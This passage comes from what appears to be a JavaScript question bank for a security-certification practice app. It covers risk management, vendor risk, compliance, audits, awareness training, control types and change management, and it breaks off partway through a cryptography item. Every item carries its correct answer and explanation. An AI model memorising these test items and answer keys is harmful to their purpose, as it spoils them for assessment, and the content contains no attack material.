= asset value x exposure factor = $200,000 x 0.25 = $50,000. ALE = SLE x ARO = $50,000 x 0.2 = $10,000 per year.","reference":"Objective 5.2 - Risk management"},{"id":"dx144","type":"mcq-single","domain":"5.0","obj":"5.2","stem":"A risk team plots likelihood against impact on a five-by-five grid and colours the cells red, amber or green. Which assessment approach is this?","options":[{"id":"A","text":"Quantitative risk assessment","correct":false},{"id":"B","text":"Business impact analysis","correct":false},{"id":"C","text":"Penetration testing","correct":false},{"id":"D","text":"Qualitative risk assessment","correct":true}],"explanation":"A likelihood-impact heat map produces relative rankings without monetary values, which is qualitative. Quantitative assessment assigns monetary figures such as SLE and ALE.","reference":"Objective 5.2 - Risk management"},{"id":"dx145","type":"mcq-single","domain":"5.0","obj":"5.2","stem":"An organisation buys cyber-insurance to cover ransomware losses. Which risk treatment has been applied?","options":[{"id":"A","text":"Avoid","correct":false},{"id":"B","text":"Mitigate","correct":false},{"id":"C","text":"Accept","correct":false},{"id":"D","text":"Transfer","correct":true}],"explanation":"Insurance transfers the financial consequence to a third party, although the operational and reputational risk remains. Mitigation reduces likelihood or impact through controls.","reference":"Objective 5.2 - Risk management"},{"id":"dx146","type":"mcq-single","domain":"5.0","obj":"5.2","stem":"After deploying a new endpoint control, the risk register shows the remaining exposure as medium. What is this remaining exposure called?","options":[{"id":"A","text":"Inherent risk","correct":false},{"id":"B","text":"Risk appetite","correct":false},{"id":"C","text":"Risk transfer","correct":false},{"id":"D","text":"Residual risk","correct":true}],"explanation":"Residual risk is what remains after controls are applied, as opposed to inherent risk before controls. Risk appetite is the amount of risk the organisation is willing to take.","reference":"Objective 5.2 - Risk management"},{"id":"dx147","type":"mcq-single","domain":"5.0","obj":"5.2","stem":"A risk register entry lists the risk description, the owner, the likelihood and impact scores, the planned treatment and the review date. Which element is MOST important for accountability?","options":[{"id":"A","text":"A named risk owner","correct":true},{"id":"B","text":"The likelihood score","correct":false},{"id":"C","text":"The review date","correct":false},{"id":"D","text":"The risk description","correct":false}],"explanation":"Without a named owner, nobody is accountable for delivering the treatment or accepting the exposure. The other fields describe the risk but do not assign responsibility.","reference":"Objective 5.2 - Risk management"},{"id":"dx148","type":"mcq-single","domain":"5.0","obj":"5.2","stem":"A company chooses not to enter a market because the regulatory and fraud exposure cannot be brought within its stated risk limits. Which risk response is this?","options":[{"id":"A","text":"Acceptance","correct":false},{"id":"B","text":"Avoidance","correct":true},{"id":"C","text":"Transfer","correct":false},{"id":"D","text":"Mitigation","correct":false}],"explanation":"Declining the activity removes the risk entirely, which is avoidance. Acceptance would mean proceeding and absorbing the exposure.","reference":"Objective 5.2 - Risk management"},{"id":"dx149","type":"mcq-single","domain":"5.0","obj":"5.3","stem":"A vendor agreement specifies 99.9% availability, a four-hour response time and service credits if targets are missed. Which type of agreement is this?","options":[{"id":"A","text":"Memorandum of understanding","correct":false},{"id":"B","text":"Non-disclosure agreement","correct":false},{"id":"C","text":"Statement of work","correct":false},{"id":"D","text":"Service level agreement","correct":true}],"explanation":"An SLA defines measurable service targets and remedies. An MOU records intent without enforceable targets, and an SOW defines deliverables for a project.","reference":"Objective 5.3 - Third-party risk"},{"id":"dx150","type":"mcq-single","domain":"5.0","obj":"5.3","stem":"An organisation wants contractual permission to inspect a vendor's controls and records, with or without a site visit. Which clause is required?","options":[{"id":"A","text":"Right-to-audit clause","correct":true},{"id":"B","text":"Limitation of liability","correct":false},{"id":"C","text":"Most-favoured-nation clause","correct":false},{"id":"D","text":"Force majeure clause","correct":false}],"explanation":"A right-to-audit clause preserves the customer's ability to verify the vendor's security and compliance claims. Limitation of liability caps damages but grants no inspection right.","reference":"Objective 5.3 - Third-party risk"},{"id":"dx151","type":"mcq-single","domain":"5.0","obj":"5.3","stem":"Before signing a contract, a company reviews the vendor's SOC 2 report, insurance certificate and financial statements. Which process is this?","options":[{"id":"A","text":"Due diligence","correct":true},{"id":"B","text":"Post-incident review","correct":false},{"id":"C","text":"Penetration testing","correct":false},{"id":"D","text":"Gap analysis","correct":false}],"explanation":"Due diligence gathers evidence about the vendor's security, financial stability and legal standing before commitment. A gap analysis compares controls with a framework, which may be part of due diligence but is narrower.","reference":"Objective 5.3 - Third-party risk"},{"id":"dx152","type":"mcq-single","domain":"5.0","obj":"5.3","stem":"A cloud provider subcontracts part of its platform to a fourth party without informing customers. Which third-party risk control should have prevented this?","options":[{"id":"A","text":"Contractual flow-down of security obligations and notification of subcontractors","correct":true},{"id":"B","text":"A larger service credit in the vendor's SLA","correct":false},{"id":"C","text":"A shorter contract term with the vendor","correct":false},{"id":"D","text":"Annual penetration testing of the customer's own network","correct":false}],"explanation":"Flow-down clauses extend the customer's requirements to subcontractors and require notification before they are engaged. Service credits compensate for failures but do not prevent unapproved subprocessing.","reference":"Objective 5.3 - Third-party risk"},{"id":"dx153","type":"mcq-single","domain":"5.0","obj":"5.3","stem":"Migrating away from a SaaS platform would require rewriting integrations and exporting data in a proprietary format over two years. Which risk is this?","options":[{"id":"A","text":"Supply chain attack","correct":false},{"id":"B","text":"Conflict of interest","correct":false},{"id":"C","text":"Vendor lock-in","correct":true},{"id":"D","text":"Regulatory arbitrage","correct":false}],"explanation":"Lock-in is the practical or contractual difficulty of moving to another provider, often caused by proprietary formats and deep integration. A supply chain attack is a compromise of the vendor itself.","reference":"Objective 5.3 - Third-party risk"},{"id":"dx154","type":"mcq-single","domain":"5.0","obj":"5.3","stem":"A contract ends and the customer requires proof that its data has been deleted from the vendor's systems and backups. Which clause covers this?","options":[{"id":"A","text":"Service credits for missed availability targets","correct":false},{"id":"B","text":"Escrow of the vendor's source code","correct":false},{"id":"C","text":"A mutual non-disclosure agreement","correct":false},{"id":"D","text":"Data return and destruction obligations with certification","correct":true}],"explanation":"Offboarding clauses must require return of the data in a usable format and certified destruction, including backups. Escrow protects access to software, not deletion of data.","reference":"Objective 5.3 - Third-party risk"},{"id":"dx155","type":"mcq-single","domain":"5.0","obj":"5.3","stem":"An organisation integrates a vendor's API that can read all customer records. Which control MOST directly limits the impact if the vendor is compromised?","options":[{"id":"A","text":"A longer contract term with stronger financial penalties","correct":false},{"id":"B","text":"Scoped, least-privilege API credentials with monitoring","correct":true},{"id":"C","text":"An NDA signed by the vendor's account management team","correct":false},{"id":"D","text":"An annual security questionnaire completed by the vendor","correct":false}],"explanation":"Least-privilege scoping limits what a stolen credential can reach, and monitoring plus rate limits detect or slow abuse. NDAs and reviews do not constrain technical access.","reference":"Objective 5.3 - Third-party risk"},{"id":"dx156","type":"mcq-single","domain":"5.0","obj":"5.3","stem":"A critical supplier is acquired by a company in a jurisdiction with weaker data-protection law. Which action should the customer take FIRST?","options":[{"id":"A","text":"Terminate the contract immediately without reviewing its terms","correct":false},{"id":"B","text":"Assess it against the contract and law, then require notice or renegotiate","correct":true},{"id":"C","text":"Continue unchanged and raise the issue at the next annual audit","correct":false},{"id":"D","text":"Accept the change because the supplier remains certified","correct":false}],"explanation":"A change of control is a material change that must be assessed against contractual and legal obligations before deciding whether to accept, renegotiate or exit. Immediate termination may breach the customer's own obligations.","reference":"Objective 5.3 - Third-party risk"},{"id":"dx157","type":"mcq-single","domain":"5.0","obj":"5.4","stem":"An organisation processes EU residents' personal data and receives a verified erasure request that is not subject to any legal exception. What must it do?","options":[{"id":"A","text":"Archive the data indefinitely in case the customer returns","correct":false},{"id":"B","text":"Refuse the request because the data is already encrypted","correct":false},{"id":"C","text":"Erase the data across systems and instruct processors to do the same","correct":true},{"id":"D","text":"Pseudonymise the data and keep it for analytics","correct":false}],"explanation":"The right to erasure requires deletion without undue delay across the controller's systems and its processors, unless a legal exception such as a retention obligation applies. Encryption does not remove the obligation.","reference":"Objective 5.4 - Compliance"},{"id":"dx158","type":"mcq-single","domain":"5.0","obj":"5.4","stem":"A retailer wants to reduce the number of systems that fall within PCI DSS scope. Which action MOST effectively reduces scope?","options":[{"id":"A","text":"Flatten the network into one VLAN to simplify monitoring","correct":false},{"id":"B","text":"Segment the cardholder environment and tokenise card numbers","correct":true},{"id":"C","text":"Store card numbers in an encrypted spreadsheet on a share","correct":false},{"id":"D","text":"Rely on the payment processor's compliance for all systems","correct":false}],"explanation":"Segmentation plus tokenisation keeps card data confined to a small environment and removes it from downstream systems, which shrinks scope. Storing card data anywhere else expands scope regardless of encryption.","reference":"Objective 5.4 - Compliance"},{"id":"dx159","type":"mcq-single","domain":"5.0","obj":"5.3","stem":"Two hospitals agree in writing to share anonymised research data. The document sets out each party's responsibilities in more detail than a statement of intent, but it is not a service contract with penalties. Which agreement type is this?","options":[{"id":"A","text":"Memorandum of understanding (MOU)","correct":false},{"id":"B","text":"Service level agreement (SLA)","correct":false},{"id":"C","text":"Memorandum of agreement (MOA)","correct":true},{"id":"D","text":"Non-disclosure agreement (NDA)","correct":false}],"explanation":"An MOA records specific responsibilities that both parties agree to, going further than an MOU, which only states intent. An SLA defines measurable service targets with penalties, and an NDA only covers confidentiality.","reference":"Objective 5.3 - Agreement types"},{"id":"dx160","type":"mcq-single","domain":"5.0","obj":"5.4","stem":"A customer asks a cloud provider for evidence that its security controls operated effectively for the whole of last year, not just on one day. Which report BEST provides this?","options":[{"id":"A","text":"A SOC 2 Type II report covering the period","correct":true},{"id":"B","text":"A SOC 2 Type I report for a single date","correct":false},{"id":"C","text":"A marketing brochure describing the controls","correct":false},{"id":"D","text":"A penetration test report","correct":false}],"explanation":"Type II reports on the design and operating effectiveness of controls over a period, which is what financial-reporting audits need. Type I covers only a point in time.","reference":"Objective 5.4 - Compliance"},{"id":"dx161","type":"mcq-single","domain":"5.0","obj":"5.4","stem":"A regulator fines a company for failing to report a breach within the required window. Which compliance failure does this illustrate?","options":[{"id":"A","text":"Missed mandatory reporting obligations and their legal consequences","correct":true},{"id":"B","text":"Insufficient encryption of the breached data at rest","correct":false},{"id":"C","text":"Weak access control on the compromised system","correct":false},{"id":"D","text":"Inadequate testing of backups before the breach","correct":false}],"explanation":"Many regimes impose deadlines for notifying regulators or affected individuals, with penalties for late reporting. Encryption or access-control weaknesses may have caused the breach but not the reporting failure.","reference":"Objective 5.4 - Compliance"},{"id":"dx162","type":"mcq-single","domain":"5.0","obj":"5.4","stem":"Before launching a new analytics feature that profiles customers, a team documents the data flows, purposes and risks to individuals, and identifies mitigations. Which artifact is this?","options":[{"id":"A","text":"A business continuity plan","correct":false},{"id":"B","text":"A service level objective","correct":false},{"id":"C","text":"A statement of work","correct":false},{"id":"D","text":"A privacy impact assessment","correct":true}],"explanation":"A PIA (or DPIA) evaluates the privacy risk of a new processing activity before it goes live and records the mitigations. BCP and SLOs address availability and service targets.","reference":"Objective 5.4 - Compliance"},{"id":"dx163","type":"mcq-single","domain":"5.0","obj":"5.4","stem":"A company collects marketing consent with pre-ticked boxes. Which compliance requirement does this violate?","options":[{"id":"A","text":"Consent must be an affirmative, specific and informed action","correct":true},{"id":"B","text":"Consent must be renewed by the data subject every thirty days","correct":false},{"id":"C","text":"Consent must be given in writing on a signed paper form","correct":false},{"id":"D","text":"Consent must be recorded and approved by the regulator","correct":false}],"explanation":"Pre-ticked boxes do not demonstrate an affirmative choice, so consent is not valid. Written form is not required, and renewal frequency is not a general legal rule.","reference":"Objective 5.4 - Compliance"},{"id":"dx164","type":"mcq-single","domain":"5.0","obj":"5.5","stem":"An organisation's own compliance team reviews whether controls match its internal standard and reports findings to management. Which activity is this?","options":[{"id":"A","text":"External audit","correct":false},{"id":"B","text":"Internal audit","correct":true},{"id":"C","text":"Penetration test","correct":false},{"id":"D","text":"Threat hunt","correct":false}],"explanation":"An internal audit is performed by or for the organisation to assess conformity with its own requirements. An external audit is performed by an independent third party.","reference":"Objective 5.5 - Audits and assessments"},{"id":"dx165","type":"mcq-single","domain":"5.0","obj":"5.5","stem":"The board asks why it should fund an annual penetration test when the security team already runs monthly vulnerability assessments. Which statement BEST distinguishes the penetration test?","options":[{"id":"A","text":"A penetration test only lists missing patches and misconfigurations","correct":false},{"id":"B","text":"A penetration test attempts to chain and exploit weaknesses to determine real impact","correct":true},{"id":"C","text":"A vulnerability assessment is performed manually without any tools","correct":false},{"id":"D","text":"A penetration test can only be performed by a regulator","correct":false}],"explanation":"Penetration testing validates exploitability and business impact by attempting controlled attacks, whereas a vulnerability assessment enumerates and classifies weaknesses without proving exploitation.","reference":"Objective 5.5 - Audits and assessments"},{"id":"dx166","type":"mcq-single","domain":"5.0","obj":"5.5","stem":"A regulator accepts a signed statement from an independent assessor confirming that a payment processor's controls are in place and operating. Which term describes this statement?","options":[{"id":"A","text":"Self-assessment","correct":false},{"id":"B","text":"Attestation","correct":true},{"id":"C","text":"Risk register entry","correct":false},{"id":"D","text":"Gap analysis","correct":false}],"explanation":"An attestation is a formal confirmation, often by an independent party, that controls exist and operate as described. A self-assessment is performed by the organisation itself, a risk register tracks risks, and a gap analysis compares current controls with a target.","reference":"Objective 5.5 - Attestation"},{"id":"dx167","type":"mcq-single","domain":"5.0","obj":"5.5","stem":"An audit report rates a missing host-baseline control as high severity. What should the organisation do NEXT?","options":[{"id":"A","text":"Downgrade the rating so the finding does not escalate","correct":false},{"id":"B","text":"Wait until the next annual audit before acting on it","correct":false},{"id":"C","text":"Accept the risk without an owner or review date","correct":false},{"id":"D","text":"Assign an owner, agree a remediation date and track the finding to closure","correct":true}],"explanation":"Findings need an accountable owner, a committed date and tracked remediation so the risk is closed and can be re-tested. Re-rating or ignoring the finding leaves the gap open.","reference":"Objective 5.5 - Audits and assessments"},{"id":"dx168","type":"mcq-single","domain":"5.0","obj":"5.5","stem":"A regulator requires an independent assessment of a financial institution's security controls against a published framework. Which type of assessment fits?","options":[{"id":"A","text":"An internal self-assessment reported to management only","correct":false},{"id":"B","text":"A vulnerability scan of the external perimeter","correct":false},{"id":"C","text":"A tabletop exercise with the executive team","correct":false},{"id":"D","text":"An external assessment performed by an independent qualified party","correct":true}],"explanation":"Independence is the defining requirement, so an external party must perform the assessment. Self-assessment, scanning and tabletops may support it but do not satisfy independence.","reference":"Objective 5.5 - Audits and assessments"},{"id":"dx169","type":"mcq-single","domain":"5.0","obj":"5.5","stem":"During an audit, staff describe how access requests are approved, but the auditor finds no tickets for any request. Which audit conclusion is MOST appropriate?","options":[{"id":"A","text":"The control is designed but not operating effectively","correct":true},{"id":"B","text":"The control operates effectively because staff can describe it","correct":false},{"id":"C","text":"The control is not required","correct":false},{"id":"D","text":"The audit scope should exclude access management","correct":false}],"explanation":"A described process with no evidence of execution shows a design that is not operating as intended. Effective operation requires artefacts that demonstrate the control ran.","reference":"Objective 5.5 - Audits and assessments"},{"id":"dx170","type":"mcq-single","domain":"5.0","obj":"5.5","stem":"A company wants an independent check that its cloud configuration meets its own hardening standard before a customer audit. Which activity fits BEST?","options":[{"id":"A","text":"A penetration test of the customer's public website","correct":false},{"id":"B","text":"A business impact analysis of the hosted services","correct":false},{"id":"C","text":"A configuration compliance assessment against the baseline","correct":true},{"id":"D","text":"A subscription to a commercial threat-intelligence feed","correct":false}],"explanation":"Assessing configuration against a documented baseline shows whether the environment meets the standard and produces evidence for the forthcoming audit. A BIA estimates impact, and threat feeds inform detection.","reference":"Objective 5.5 - Audits and assessments"},{"id":"dx171","type":"mcq-single","domain":"5.0","obj":"5.6","stem":"After a phishing simulation, 18% of recipients clicked the link and 41% reported it. Which metric MOST directly demonstrates that the reporting culture is working?","options":[{"id":"A","text":"The report rate","correct":true},{"id":"B","text":"The click rate","correct":false},{"id":"C","text":"The number of emails delivered","correct":false},{"id":"D","text":"The number of training modules assigned","correct":false}],"explanation":"A high report rate shows that staff recognise suspicious mail and know how to raise it, which is the behaviour the programme wants. The click rate shows exposure but not reporting behaviour.","reference":"Objective 5.6 - Security awareness"},{"id":"dx172","type":"mcq-single","domain":"5.0","obj":"5.6","stem":"New staff must complete security awareness training within their first week, and all staff must refresh annually. Which pair of training types does this describe?","options":[{"id":"A","text":"Corrective and remedial training","correct":false},{"id":"B","text":"Role-based and executive training","correct":false},{"id":"C","text":"Initial and recurring awareness training","correct":true},{"id":"D","text":"Phishing and vishing simulation","correct":false}],"explanation":"Onboarding training is the initial step and the annual refresh is the recurring requirement. Corrective training follows an incident or failed test.","reference":"Objective 5.6 - Security awareness"},{"id":"dx173","type":"mcq-single","domain":"5.0","obj":"5.6","stem":"An employee falls for two vishing calls in a quarter in which real social-engineering losses occurred. Which training is MOST appropriate?","options":[{"id":"A","text":"A general email reminding staff of the security policy","correct":false},{"id":"B","text":"Repeating the full onboarding video for the whole company","correct":false},{"id":"C","text":"Targeted corrective training on social engineering with practical verification steps","correct":true},{"id":"D","text":"Suspending the employees involved until an inquiry ends","correct":false}],"explanation":"Corrective training addresses the specific behaviour that failed with practical guidance. Generic reminders and onboarding material repeat content the employee already saw.","reference":"Objective 5.6 - Security awareness"},{"id":"dx174","type":"mcq-single","domain":"5.0","obj":"5.6","stem":"Awareness content for finance differs from content for developers. Which programme element does this reflect?","options":[{"id":"A","text":"One-size-fits-all annual training for every employee","correct":false},{"id":"B","text":"Role-based training aligned to the risks of each function","correct":true},{"id":"C","text":"Briefings delivered only to the executive team","correct":false},{"id":"D","text":"Annual acknowledgement of the acceptable use policy","correct":false}],"explanation":"Different roles face different threats - invoice fraud for finance, secure coding and secrets handling for developers - so content and exercises should be tailored to each function.","reference":"Objective 5.6 - Security awareness"},{"id":"dx175","type":"mcq-single","domain":"5.0","obj":"5.6","stem":"A programme wants staff to report suspicious messages in one click and receive immediate feedback on whether the message was malicious. Which capability supports this?","options":[{"id":"A","text":"A phishing-report button integrated with the mail platform and the security team","correct":true},{"id":"B","text":"A monthly email reminding staff to be careful","correct":false},{"id":"C","text":"A firewall rule blocking all external mail","correct":false},{"id":"D","text":"A policy requiring staff to forward suspicious mail to a shared inbox","correct":false}],"explanation":"One-click reporting lowers friction, and confirmation closes the loop so staff see that reporting matters. Manual forwarding and reminders add effort without feedback.","reference":"Objective 5.6 - Security awareness"},{"id":"dx176","type":"mcq-single","domain":"5.0","obj":"5.6","stem":"Which pair of metrics BEST shows whether an awareness programme is changing behaviour over time?","options":[{"id":"A","text":"Number of training hours delivered and budget spent","correct":false},{"id":"B","text":"Simulation click rate and report rate tracked per quarter","correct":true},{"id":"C","text":"Number of policies published and pages read","correct":false},{"id":"D","text":"Headcount trained and intranet visits","correct":false}],"explanation":"Click and report rates measure what people actually do when tested, so trends show behaviour change. Hours delivered and pages read measure activity, not behaviour.","reference":"Objective 5.6 - Security awareness"},{"id":"dx177","type":"mcq-single","domain":"5.0","obj":"5.6","stem":"Executives are targeted with whaling emails and are exempt from the general awareness course. Which action is MOST appropriate?","options":[{"id":"A","text":"Tailored executive briefings plus inclusion in simulations","correct":true},{"id":"B","text":"Exempt them because of their seniority and schedule","correct":false},{"id":"C","text":"Send them the standard course without any changes","correct":false},{"id":"D","text":"Have legal review all executive email before sending","correct":false}],"explanation":"Senior staff face high-value targeting and can authorize payments or share sensitive information, so they need specific, realistic practice. Exempting them removes the control exactly where the impact is highest.","reference":"Objective 5.6 - Security awareness"},{"id":"dx178","type":"mcq-single","domain":"5.0","obj":"5.6","stem":"Which awareness topic MOST directly addresses the risk of an employee holding the door open for a stranger in a badge-controlled area?","options":[{"id":"A","text":"Physical security awareness, including tailgating","correct":true},{"id":"B","text":"Password hygiene and passphrase guidance","correct":false},{"id":"C","text":"Secure coding practices for developers","correct":false},{"id":"D","text":"Data classification and labelling rules","correct":false}],"explanation":"Tailgating is a physical social-engineering tactic, so awareness must cover challenging unknown visitors and following visitor procedures. Password and coding topics are unrelated.","reference":"Objective 5.6 - Security awareness"},{"id":"dx179","type":"mcq-single","domain":"5.0","obj":"5.6","stem":"A programme records the percentage of staff who acknowledge the acceptable use policy within thirty days of joining. Which requirement does this meet?","options":[{"id":"A","text":"Technical enforcement of least privilege","correct":false},{"id":"B","text":"Continuous phishing simulation","correct":false},{"id":"C","text":"Documented acknowledgement of policy obligations","correct":true},{"id":"D","text":"Third-party due diligence","correct":false}],"explanation":"Acknowledgement creates a record that staff were informed of their obligations. It complements technical controls but is an administrative/training activity.","reference":"Objective 5.6 - Security awareness"},{"id":"dx180","type":"mcq-single","domain":"5.0","obj":"5.6","stem":"Reminders sent during a busy quarter produce a measurable drop in completion, and the team adds short in-workflow microlearning. Which programme improvement is this?","options":[{"id":"A","text":"Adapting delivery to improve engagement and completion while keeping content relevant","correct":true},{"id":"B","text":"Reducing the scope of the training programme to save time","correct":false},{"id":"C","text":"Removing the annual training requirement for staff","correct":false},{"id":"D","text":"Outsourcing the entire programme to a single vendor","correct":false}],"explanation":"The change adjusts format and timing so staff actually complete and retain the content. It does not reduce the requirement or outsource accountability.","reference":"Objective 5.6 - Security awareness"}];
const DOMAIN_EXPANSION_PBQ=[{"id":"pbq062","type":"pbq-placement","domain":"1.0","obj":"1.1","title":"Security Control Type Classification","scenario":"A controls catalogue is being reviewed. Place each control in the zone for the control TYPE it represents.","items":[{"id":"k1","label":"A firewall rule that blocks inbound SMB from the internet","icon":"shield","correct":"preventive"},{"id":"k2","label":"A WAF rule that rejects requests containing injection patterns","icon":"alert","correct":"preventive"},{"id":"k3","label":"An IDS signature that raises an alert on a port scan","icon":"target","correct":"detective"},{"id":"k4","label":"A file-integrity monitor that reports a changed system binary","icon":"file","correct":"detective"},{"id":"k5","label":"A restore of the finance database from last night's backup","icon":"refresh","correct":"corrective"},{"id":"k6","label":"Rebuilding a compromised host from a known-good image","icon":"check","correct":"corrective"},{"id":"k7","label":"Security signage and lighting around a loading bay","icon":"home","correct":"deterring"},{"id":"k8","label":"A visible alarm bell on a perimeter fence with no monitoring","icon":"alert","correct":"deterring"},{"id":"k9","label":"An inline IPS protecting an appliance the vendor will not patch","icon":"shield","correct":"compensating"},{"id":"k10","label":"Extra monitoring and isolation for a system that cannot support MFA","icon":"file","correct":"compensating"},{"id":"k11","label":"An acceptable use policy defining permitted software","icon":"study","correct":"directive"},{"id":"k12","label":"A signed rule requiring staff to lock screens when away","icon":"file","correct":"directive"}],"zones":[{"id":"preventive","label":"Preventive","desc":"Stops the action"},{"id":"detective","label":"Detective","desc":"Finds or reports the action"},{"id":"corrective","label":"Corrective","desc":"Restores after an event"},{"id":"deterring","label":"Deterring","desc":"Discourages the attempt"},{"id":"compensating","label":"Compensating","desc":"Substitutes for an unavailable control"},{"id":"directive","label":"Directive","desc":"Directs required behaviour"}],"explanation":"Blocking controls are preventive, reporting controls are detective, recovery actions are corrective, discouragement is deterring, substitution for a control that cannot be applied is compensating, and rules that direct behaviour are directive. A control can have more than one mechanism, but its classification follows its primary purpose.","reference":"Objective 1.1 - Security concepts and controls"},{"id":"pbq063","type":"pbq-compliance","domain":"1.0","obj":"1.1","title":"Control Category Matching","scenario":"A security programme classifies its controls by category. Match each control to the category it primarily represents.","pairs":[{"id":"c1","scenario":"An endpoint agent enforces disk encryption.","correct":"Technical"},{"id":"c2","scenario":"A SIEM correlates events and raises alerts.","correct":"Technical"},{"id":"c3","scenario":"The board approves the information security policy annually.","correct":"Managerial"},{"id":"c4","scenario":"A risk assessment is signed off before a new system goes live.","correct":"Managerial"},{"id":"c5","scenario":"Bollards stop vehicles approaching the data hall.","correct":"Physical"},{"id":"c6","scenario":"Badge readers restrict entry to the server room.","correct":"Physical"},{"id":"c7","scenario":"The SOC runs a documented shift handover for open incidents.","correct":"Operational"},{"id":"c8","scenario":"Staff perform a daily check of backup completion before releasing the batch job.","correct":"Operational"}],"frameworks":["Technical","Managerial","Physical","Operational"],"explanation":"Technical (logical) controls act through systems, managerial (administrative) controls act through governance and approval processes, physical (environmental) controls act on facilities, and operational controls are the day-to-day people-driven routines that keep the other three working.","reference":"Objective 1.1 - Security concepts and controls"},{"id":"pbq064","type":"pbq-placement","domain":"1.0","obj":"1.2","title":"Security Objective Classification","scenario":"A design review lists twelve requirements. Place each requirement in the zone for the security objective it primarily serves.","items":[{"id":"o1","label":"Patient records are readable only by the treating clinical team","icon":"file","correct":"confidentiality"},{"id":"o2","label":"Card numbers are encrypted at rest with keys held in a KMS","icon":"shield","correct":"confidentiality"},{"id":"o3","label":"A hash on each transaction detects any alteration after posting","icon":"check","correct":"integrity"},{"id":"o4","label":"A checksum is compared after transfer to detect corruption","icon":"grid","correct":"integrity"},{"id":"o5","label":"The booking service stays online through the loss of one server","icon":"refresh","correct":"availability"},{"id":"o6","label":"A UPS covers the gap before the generator starts","icon":"clock","correct":"availability"},{"id":"o7","label":"A signed contract proves the counterparty approved the terms","icon":"file","correct":"nonrepudiation"},{"id":"o8","label":"A digitally signed email the sender cannot later deny sending","icon":"target","correct":"nonrepudiation"},{"id":"o9","label":"A user proves identity with a passkey before any access is granted","icon":"shield","correct":"authentication"},{"id":"o10","label":"The application checks that the caller may read the requested record","icon":"grid","correct":"authorization"},{"id":"o11","label":"Each privileged session is recorded and attributed to an individual","icon":"file","correct":"accounting"},{"id":"o12","label":"A pay-as-you-go meter records the resources each team consumed","icon":"clock","correct":"accounting"}],"zones":[{"id":"confidentiality","label":"Confidentiality","desc":"Only authorised readers"},{"id":"integrity","label":"Integrity","desc":"Data is unaltered and trustworthy"},{"id":"availability","label":"Availability","desc":"Service is reachable when needed"},{"id":"nonrepudiation","label":"Non-repudiation","desc":"Origin cannot be denied"},{"id":"authentication","label":"Authentication","desc":"Proving who the principal is"},{"id":"authorization","label":"Authorization","desc":"Deciding what the principal may do"},{"id":"accounting","label":"Accounting","desc":"Recording what was done"}],"explanation":"Confidentiality restricts reading, integrity detects or prevents alteration, availability keeps the service reachable, non-repudiation proves origin, authentication proves identity, authorization decides permissions, and accounting records activity. The last three together make up AAA.","reference":"Objective 1.2 - Fundamental security concepts"},{"id":"pbq065","type":"pbq-compliance","domain":"1.0","obj":"1.3","title":"Change Management Artifact Matching","scenario":"A change advisory board reviews its documentation standard. Match each requirement to the artifact or concept that satisfies it.","pairs":[{"id":"m1","scenario":"What the change touches, who is affected and which systems depend on it.","correct":"Impact analysis"},{"id":"m2","scenario":"The exact steps and decision point for reverting if the change fails.","correct":"Backout plan"},{"id":"m3","scenario":"The body that reviews risk and approves the change schedule.","correct":"Change advisory board"},{"id":"m4","scenario":"Proof the change was validated in a representative environment.","correct":"Test results"},{"id":"m5","scenario":"The period reserved for implementing changes with reduced business risk.","correct":"Maintenance window"},{"id":"m6","scenario":"History of who changed what, with a diff and the ability to revert.","correct":"Version control"},{"id":"m7","scenario":"The repeatable steps for a routine technical task.","correct":"Standard operating procedure"},{"id":"m8","scenario":"A period when no production changes are permitted to protect a peak event.","correct":"Change freeze"}],"frameworks":["Impact analysis","Backout plan","Change advisory board","Test results","Maintenance window","Version control","Standard operating procedure","Change freeze"],"explanation":"Impact analysis scopes the blast radius, the backout plan defines reversal, the CAB approves, test results evidence validation, the maintenance window limits business exposure, version control records and reverses code, SOPs standardise routine work, and a freeze protects peak periods by accepting the risk of not changing.","reference":"Objective 1.3 - Change management"},{"id":"pbq066","type":"pbq-placement","domain":"1.0","obj":"1.3","title":"Change Type Classification","scenario":"A service desk classifies incoming changes. Place each change in the zone for the change type it represents.","items":[{"id":"h1","label":"Monthly operating system patching using a pre-approved playbook","icon":"refresh","correct":"standard"},{"id":"h2","label":"Adding a user to an existing application role via an approved catalogue item","icon":"file","correct":"standard"},{"id":"h3","label":"Upgrading a database engine across three production clusters","icon":"grid","correct":"normal"},{"id":"h4","label":"Migrating the finance application to a new subnet","icon":"cloud","correct":"normal"},{"id":"h5","label":"Emergency fix for a payment outage outside the weekly window","icon":"alert","correct":"emergency"},{"id":"h6","label":"Immediate patch for an actively exploited zero-day on an internet-facing service","icon":"target","correct":"emergency"},{"id":"h7","label":"An engineer reconfigures a production switch with no request, approval or record","icon":"shield","correct":"unauthorised"},{"id":"h8","label":"A developer pushes code straight to production from a laptop at peak time","icon":"file","correct":"unauthorised"}],"zones":[{"id":"standard","label":"Standard change","desc":"Pre-approved, low risk, repeatable"},{"id":"normal","label":"Normal change","desc":"Reviewed and scheduled by the CAB"},{"id":"emergency","label":"Emergency change","desc":"Expedited, documented afterwards"},{"id":"unauthorised","label":"Unauthorised change","desc":"No request, approval or record"}],"explanation":"Standard changes are pre-approved because they are routine and low risk, normal changes go through the CAB, emergency changes are expedited but still recorded and reviewed afterwards, and a change with no request, approval or record is unauthorised regardless of intent.","reference":"Objective 1.3 - Change management"},{"id":"pbq067","type":"pbq-sequence","domain":"1.0","obj":"1.3","title":"Change Management Process Ordering","scenario":"A new payment gateway configuration must be rolled out to production. Order the activities from FIRST to LAST. One action is not part of a controlled change - place it in the Invalid Step zone.","items":[{"id":"p0","label":"Raise the change request with scope, affected systems and rationale","correctPosition":0},{"id":"p1","label":"Perform impact analysis including dependencies and affected users","correctPosition":1},{"id":"p2","label":"Document the backout plan and the rollback decision point","correctPosition":2},{"id":"p3","label":"Test in a representative environment and attach the results","correctPosition":3},{"id":"p4","label":"Obtain CAB or delegated approval and schedule the maintenance window","correctPosition":4},{"id":"p5","label":"Implement during the window and verify the service is healthy","correctPosition":5},{"id":"p6","label":"Record the outcome, close the change and update the configuration record","correctPosition":6},{"id":"ch-invalid","label":"Deploy to production during peak hours and submit the paperwork only if customers complain","correctPosition":-1,"invalid":true}],"explanation":"A controlled change runs request, impact analysis, backout planning, testing, approval and scheduling, implementation with verification, then record closure. Deploying at peak without approval and documenting only after complaints inverts every safeguard.","reference":"Objective 1.3 - Change management"},{"id":"pbq068","type":"pbq-placement","domain":"1.0","obj":"1.4","title":"Cryptographic Primitive Classification","scenario":"An engineering review catalogues twelve cryptographic uses. Place each one in the zone for the primitive it primarily relies on.","items":[{"id":"q1","label":"Bulk encryption of a 4 TB archive with a single secret key","icon":"shield","correct":"symmetric"},{"id":"q2","label":"Disk encryption using AES-XTS under a TPM-sealed 